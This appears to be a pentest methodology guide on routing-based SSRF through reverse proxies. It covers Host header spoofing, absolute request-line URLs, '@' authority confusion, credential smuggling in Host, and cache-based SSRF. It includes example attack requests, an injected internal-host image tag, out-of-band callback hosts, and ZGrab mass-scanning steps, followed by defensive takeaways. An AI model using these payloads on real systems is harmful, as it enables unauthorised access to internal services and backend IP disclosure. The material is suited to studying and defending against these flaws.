# Reverse Proxy Misrouting via Host Header Manipulation and URL Authority Confusion

## Overview

Reverse proxies, load balancers, and backend analytics systems sit in privileged network positions with access to internal services that are unreachable from public internet. By sending malformed Host headers, `@`-prefixed paths, and ambiguous request-line URLs, reverse proxy can be tricked into misrouting requests to attacker-controlled or internal hosts — effectively creating routing-based SSRF that bypasses typical SSRF limitations. Unlike classic SSRF (which is constrained by server-side HTTP library), routing-based SSRF gives full HTTP control over forwarded request. Backend analytics systems that crawl `Referer` URLs or fetch `X-Wap-Profile` resources extend this attack surface further, creating delayed blind SSRF channels hours or days after original request.

## Indicators of Vulnerability

- target application sits behind reverse proxy, CDN, or load balancer
- proxy forwards client-supplied `Host` header to backend without validation
- absolute URL in request line (`GET http://other-host/ HTTP/1.1`) causes proxy to forward to specified host instead of configured backend
- path beginning with `@` is not rejected by proxy and causes URL authority confusion in backend
- `Host` header accepts `user:password@hostname` syntax and proxy routes based on hostname while backend connects to embedded host
- Backend systems (analytics, caching, WAF sensors) make out-of-band HTTP requests to URLs found in `Referer`, `X-Wap-Profile`, or similar headers

## Exploitation Methodology

### Technique 1: Invalid Host header — direct proxy forwarding

Send request where `Host` header is replaced with attacker-controlled hostname. Some reverse proxies forward request to host specified in `Host` header than configured upstream, granting access to any internal service addressable from proxy's network.

### Technique 2: Absolute URL in request line

Use absolute URL in HTTP request line while keeping valid `Host` header. Many reverse proxies use request-line URL for routing than `Host` header, so request is forwarded to internal host named in request line even though `Host` appears legitimate.

### Technique 3: @ in path — URL authority confusion

Prefix request path with `@attacker.example.com`. URL parsers that interpret path as full URL treat `@` as userinfo/host delimiter, resolving authority to `attacker.example.com`. Proxy rewrites target as `http://backend@attacker.example.com/`, routing full request to attacker.

### Technique 4: Ambiguous port in Host — credential smuggling

Set `Host` header to `target.example.com:80@attacker.example.com`. Proxy routes request to correct backend (reading hostname before `@`). However, backend URL parser interprets `80` as password credential and `attacker.example.com` as actual host, causing it to connect outbound to attacker — revealing backend's real IP and any forwarded request details.

### Technique 5: Cache-based SSRF escalation

When reverse proxy pre-fetches or pre-caches linked resources from responses:

1. Find reflected XSS or HTML injection point on backend application
2. Inject image or resource tag pointing to internal host: `<img src="http://internal-host/path/fake.jpg"/>`
3. Caching proxy fetches referenced "resource" from internal host as part of its caching pipeline
4. Retrieve cached response — it contains content from internal service

### Scaling with ZGrab

1. Build target list from programme scope combined with passive DNS datasets
2. Scan with ZGrab (HTTP/1.1 + HTTPS support) across all in-scope IPs
3. Use up to 5 hostnames per IP; test both HTTP and HTTPS with `X-Forwarded-Proto` variations
4. Inject unique out-of-band collector identifiers per target for automatic correlation of callbacks
5. Use wildcard DNS + wildcard SSL + multiple protocol listeners on collector to maximise detection coverage

## Example Requests and Responses

### Technique 1: Invalid Host header

```http
GET / HTTP/1.1
Host: attacker.example.com          # Replaced with attacker-controlled host
Connection: close
                                     # If the proxy forwards Host verbatim, the request
                                     # reaches attacker.example.com (or an internal host)
                                     # rather than the configured backend
```

### Technique 2: Absolute URL in request line

```http
GET http://internal.example.com/ HTTP/1.1   # Request line names the routing target
Host: target.example.com                    # Host header appears legitimate
Connection: close
                                             # Proxy uses the request-line URL for routing;
                                             # backend receives a request for internal.example.com
```

### Technique 3: @ in path (URL authority confusion)

```http
GET @attacker.example.com/ HTTP/1.1   # @ prefix causes URL parser to treat this as
Host: target.example.com              #   http://backend@attacker.example.com/
Connection: close                     # Proxy resolves authority to attacker.example.com
```

### Technique 4: Ambiguous host — credential smuggling

```http
GET / HTTP/1.1
Host: target.example.com:80@attacker.example.com   # Proxy reads "target.example.com" for routing
Connection: close                                   # Backend parser reads "80" as password,
                                                    #   "attacker.example.com" as the real host
                                                    # Outbound connection reveals backend's real IP
```

### Technique 5: Cache-based SSRF — injected resource reference

```html
<!-- Injected into a reflected or stored injection point on the target application -->
<img src="http://internal-host/index.php/fake.jpg"/>
<!-- The caching proxy fetches this URL from internal-host during response processing;
     the response body (HTML/JSON from internal-host) is then stored in the cache
     and can be retrieved by the attacker -->
```

## Validation and Impact Demonstration

- **Out-of-band callback**: use `http://UNIQUE-ID.oast.pro/` (oast.pro OOB interaction server) as target hostname — DNS or HTTP ping from proxy confirms misrouting
- **Internal admin interface access**: successful Technique 1 or 2 bypass may return admin UI of proxy's internal management port (e.g., Apache Traffic Server Director on port 8082) or other services only accessible from proxy's network
- **Backend IP disclosure**: Technique 4 causes backend to connect to attacker, revealing its real IP address behind proxy/CDN
- **Cache SSRF response retrieval**: after injecting Technique 5, request same URL from cache — response containing internal host content confirms exploitation
- **Coverage note**: findings may only appear on 1 of N load-balanced backend instances; repeat requests multiple times to ensure full coverage across backend pool

## Key Takeaways

- Routing-based SSRF is more powerful than classic SSRF: attacker controls full HTTP request forwarded to internal host, not URL passed to library
- attack surface includes not proxy itself but any backend system that makes out-of-band requests based on header values (`Referer` crawlers, `X-Wap-Profile` parsers, caching prefetchers) — these create delayed blind SSRF channels
- Proxies should validate that `Host` header matches configured upstream before forwarding; absolute URLs in request line should be normalised or rejected
- `@` authority confusion affects URL parsers that interpret request path as full URL; proxies should reject paths beginning with `@` or containing `://`
- Test all five techniques independently — different proxy products are vulnerable to different subsets
- OmniOAST Caido plugin automates injection of OOB identifiers across all relevant headers for scalable discovery
